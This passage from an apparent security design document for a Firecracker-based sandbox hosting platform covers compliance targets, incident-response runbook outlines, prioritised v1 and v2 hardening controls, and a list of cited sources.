- **GDPR**: helped enormously by Scaleway being an EU-headquartered, EU-data-resident provider with HDS certification on Bare Metal ([Scaleway security improvements blog](https://www.scaleway.com/en/blog/latest-security-improvements-for-your-projects/)). v1: data inventory, DPA template, sub-processor list page, deletion API for tenant data, region pinning (EU-only by default).
- **SOC 2 Type II** target: ~12 months out. Designing for it now means: immutable audit logs (already), MFA on all privileged access (already), quarterly access reviews (process), change management (PR + review on infra), monitoring + alerting (in spec). v1 doesn't pursue the audit but every control above is consistent with what an auditor will want to see ([SOC 2 startup roadmap](https://promise.legal/guides/soc2-roadmap)).
- **ISO 27001 Annex A 8.15 (Logging)**: our audit log + retention strategy maps to this directly.
- **HIPAA / PCI**: out of scope v1. PCI scope minimised by Stripe handling cards.

We deliberately avoid any v1 feature that would block a future SOC2 audit (e.g. no shared admin credentials *now* avoids retroactively unwinding them later).

---

## 20. Incident Response Runbook Outline

Every runbook starts with: **assume the breach extends one boundary further than it appears**.

### 20.1 Tenant compromise (we suspect a tenant is breaking out, mining, abusing)
1. Page on-call security.
2. Quarantine: freeze the sandbox (CPU=0, network drop), preserve memory + disk snapshot.
3. Notify the tenant via dashboard banner + email.
4. Triage: was the boundary the host? If only guest userspace → rotate sandbox-scoped tokens, return sandbox or terminate per policy. If suggestive of VMM escape → escalate to host-compromise.
5. File abuse report if external.

### 20.2 Host compromise (host-side IDS alert, anomalous syscalls from firecracker thread, unexpected outbound)
1. Page on-call.
2. **Cordon** the host: control plane stops scheduling new VMs, existing VMs **drained or killed** (per severity).
3. **Reimage** the host from known-good (PXE → fresh install → verified host kernel). Do not "clean" — destroy and rebuild.
4. Rotate every secret that touched the host: WG key, smallstep cert, host-agent JWTs.
5. Forensics: disk image to write-once storage, journald + audit log preserved, post-mortem within 7 days.
6. Public disclosure if tenant data confidentiality is in any plausible doubt.

### 20.3 Control-plane breach (suspected DB exfil, suspected admin key leak)
1. **Rotate everything**: KMS CMKs (re-encrypt), signing keys, all admin API keys, all SSO sessions invalidated, all WG mesh keys rolled.
2. Force re-auth on all customers.
3. Review audit logs (immutable copy in object storage) for the suspected window.
4. Assume customer secrets stored *in* customer sandboxes are unaffected (control plane never holds them) — communicate this clearly.
5. Customer notification within 72h per GDPR Article 33 if personal data was at risk.

### 20.4 Upstream CVE (Firecracker / KVM / kernel CVE published)
1. Triage: does it affect us? (Architecture, version, configuration check.)
2. If yes and CVSS ≥ 7: schedule rolling host patch within 72h.
3. If no remediation available but exploitable PoC exists: implement compensating controls (e.g. disable the affected device, restrict the affected syscall via Firecracker seccomp).
4. Customer comms only if exploitation is plausible *and* customer action is required.

---

## v1 Must-Haves (security minimum to go live)

1. Firecracker via **jailer**, every VM. Per-VM uid/gid, chroot, netns, mntns, pidns, dropped caps, seccomp, no_new_privs.
2. cgroup-v2 limits: cpu, memory, pids, io, no swap.
3. Host kernel: KSPP-aligned config, lockdown=confidentiality, modules disabled post-boot, hardened sysctls (§6).
4. **SMT off** on every host. Microcode current.
5. Guest kernel: minimal build, statically linked, KASLR, KSPP runtime sysctls.
6. nftables egress policy on every VM: drop RFC1918 + link-local + our internal CIDRs + port 25 + reflector ports.
7. Per-VM netns. No cross-tenant L2/L3 reachability.
8. Default-private public ingress. Wildcard TLS. HMAC shareable tokens with revocation.
9. SSH: pubkey-only, per-sandbox host key, no password, no agent forwarding by default.
10. Control plane: API keys with prefixes, per-key scopes, hashed at rest, rate-limited, audit log to immutable storage.
11. Secrets: envelope encryption with Scaleway KMS. KMS proxy. No long-lived creds in app instances.
12. mTLS over WireGuard for all inter-service traffic. Smallstep CA, 24h cert lifetimes.
13. In-VM agent holds **zero** reusable secrets. Vsock-only, schema-validated, whitelisted opcodes.
14. Base images cosign-signed; host agent verifies before boot.
15. NVMe encrypted with LUKS, key from KMS.
16. Encrypted Postgres backups, monthly restore drill.
17. Operator JIT SSH, MFA-required, no shared creds.
18. Abuse: pre-blocked spam/reflector ports, mining-pattern detection, abuse@ inbox.
19. CVE patch policy in writing: 72h host kernel, 7d Firecracker.
20. Incident runbooks (§20) in the repo and tested at least once before launch.

## v2 Should-Haves (next quarter)

1. **SPIFFE/SPIRE** for workload identity, replacing smallstep + per-service certs.
2. **HashiCorp Vault** with KMS auto-unseal for high-value secrets (signing keys, root creds).
3. **Per-tenant rootfs encryption** — for regulated tenants on-request.
4. **Confidential VMs** evaluation (AMD SEV-SNP / Intel TDX) for tenants who want host-operator-blind compute. Note: this changes the threat model (Scaleway is no longer in the TCB for memory confidentiality) and is a large architecture change.
5. **CSAM hash matching** at storage layer with NCMEC reporting workflow.
6. **SOC 2 Type II** audit kickoff; quarterly access reviews already running.
7. **DDoS protection at edge** (Scaleway LB has basic, augment with Cloudflare for the dashboard).
8. **Bug bounty program** (HackerOne or similar) with explicit safe-harbour and a payout table aligned to severity.
9. **Per-tenant custom egress allowlists** so security-conscious customers can lock their sandboxes to a known set of destinations.
10. **eBPF-based runtime detection** (Falco / Tetragon) on hosts for anomalous Firecracker thread behaviour.
11. **Live-migration of VMs** so we can patch hosts without disruption (currently means kill-and-restart with snapshot).
12. **Deterministic reproducible builds** of base kernel + rootfs, with a public transparency log of every image we ship.

---

## Sources

- [Firecracker security advisories](https://github.com/firecracker-microvm/firecracker/security)
- [Firecracker production host setup](https://github.com/firecracker-microvm/firecracker/blob/main/docs/prod-host-setup.md)
- [Firecracker design doc](https://github.com/firecracker-microvm/firecracker/blob/main/docs/design.md)
- [Firecracker NSDI'20 paper (Agache et al.)](https://www.usenix.org/system/files/nsdi20-paper-agache.pdf)
- [Firecracker vsock docs](https://github.com/firecracker-microvm/firecracker/blob/main/docs/vsock.md)
- [CVE-2026-1386 — Firecracker jailer symlink privesc](https://www.sentinelone.com/vulnerability-database/cve-2026-1386/)
- [Amazon Firecracker historical CVE list](https://stack.watch/product/amazon/firecracker/)
- [USN-7933-1 — Linux kernel KVM vulnerabilities](https://ubuntu.com/security/notices/USN-7933-1)
- [Oracle: Understanding Spectre v2 mitigations on x86](https://blogs.oracle.com/linux/understanding-spectre-v2-mitigations-on-x86)
- [Intel: sysadmin guidance for transient execution side-channel](https://www.intel.com/content/www/us/en/developer/articles/technical/software-security-guidance/best-practices/sysadmin-guidance-transient-execution-side-channel.html)
- [Red Hat L1TF advisory](https://access.redhat.com/security/vulnerabilities/L1TF)
- [The Register: disable hyperthreading for security (Greg KH)](https://www.theregister.com/2019/10/29/intel_disable_hyper_threading_linux_kernel_maintainer/)
- [Fly.io architecture](https://fly.io/docs/reference/architecture/)
- [Fly.io security and compliance](https://fly.io/docs/security/security-at-fly-io/)
- [runc CVE-2025-31133 / 52565 / 52881 (Sysdig writeup)](https://www.sysdig.com/blog/runc-container-escape-vulnerabilities)
- [CNCF runc breakout technical overview](https://www.cncf.io/blog/2025/11/28/runc-container-breakout-vulnerabilities-a-technical-overview/)
- [Cloud Hypervisor (rust-vmm) overview](https://github.com/cloud-hypervisor/cloud-hypervisor)
- [gVisor vs Kata vs Firecracker comparison (Northflank, 2025)](https://northflank.com/blog/kata-containers-vs-firecracker-vs-gvisor)
- [emirb: State of MicroVM isolation in 2026](https://emirb.github.io/blog/microvm-2026/)
- [KSPP recommended settings](https://kspp.github.io/Recommended_Settings.html)
- [kernel-hardening-checker (Alexander Popov)](https://github.com/a13xp0p0v/kernel-hardening-checker)
- [Linux kernel_lockdown(7) man page](https://man7.org/linux/man-pages/man7/kernel_lockdown.7.html)
- [Datadog: Linux LOCKDOWN should be confidentiality](https://docs.datadoghq.com/security/default_rules/def-000-3oj/)
- [AWS: defense in depth IMDS / SSRF](https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/)
- [Wiz: SSRF guide](https://www.wiz.io/academy/application-security/server-side-request-forgery)
- [Datadog Security Labs: IMDS misconfiguration](https://securitylabs.datadoghq.com/articles/misconfiguration-spotlight-imds/)
- [Ajitabh Pandey: Blocking metadata access — SSRF hardening](https://ajitabhpandey.info/2026/04/blocking-metadata-access-a-simple-ssrf-hardening-win/)
- [Sigstore cosign](https://github.com/sigstore/cosign)
- [Cosign documentation](https://docs.sigstore.dev/cosign/signing/signing_with_containers/)
- [SPIFFE](https://spiffe.io/)
- [SPIRE (GitHub)](https://github.com/spiffe/spire)
- [Cilium mutual auth (SPIFFE)](https://docs.cilium.io/en/latest/network/servicemesh/mutual-authentication/mutual-authentication/)
- [Scaleway Key Manager (KMS)](https://www.scaleway.com/en/key-manager/)
- [Scaleway Secret Manager](https://www.scaleway.com/en/secret-manager/)
- [Scaleway: latest security improvements](https://www.scaleway.com/en/blog/latest-security-improvements-for-your-projects/)
- [Microsoft Security blog: cryptojacking in cloud](https://www.microsoft.com/en-us/security/blog/2023/07/25/cryptojacking-understanding-and-defending-against-cloud-compute-resource-abuse/)
- [Sysdig: detecting cryptomining attacks in the wild](https://www.sysdig.com/blog/detecting-cryptomining-attacks-in-the-wild)
- [SOC 2 startup roadmap (2025)](https://promise.legal/guides/soc2-roadmap)
- [ISO 27001 Annex A 8.15 (Logging)](https://hightable.io/iso-27001-annex-a-8-15-logging/)
- [Infosecurity Magazine: backup compliance for SOC2 / ISO27001](https://www.infosecurity-magazine.com/blogs/ensuring-backup-compliance-soc2/)
- [E2B: open-source AI agent sandbox](https://github.com/e2b-dev/E2B)
- [Blaxel: container escape vulnerabilities — AI agent security 2026](https://blaxel.ai/blog/container-escape)
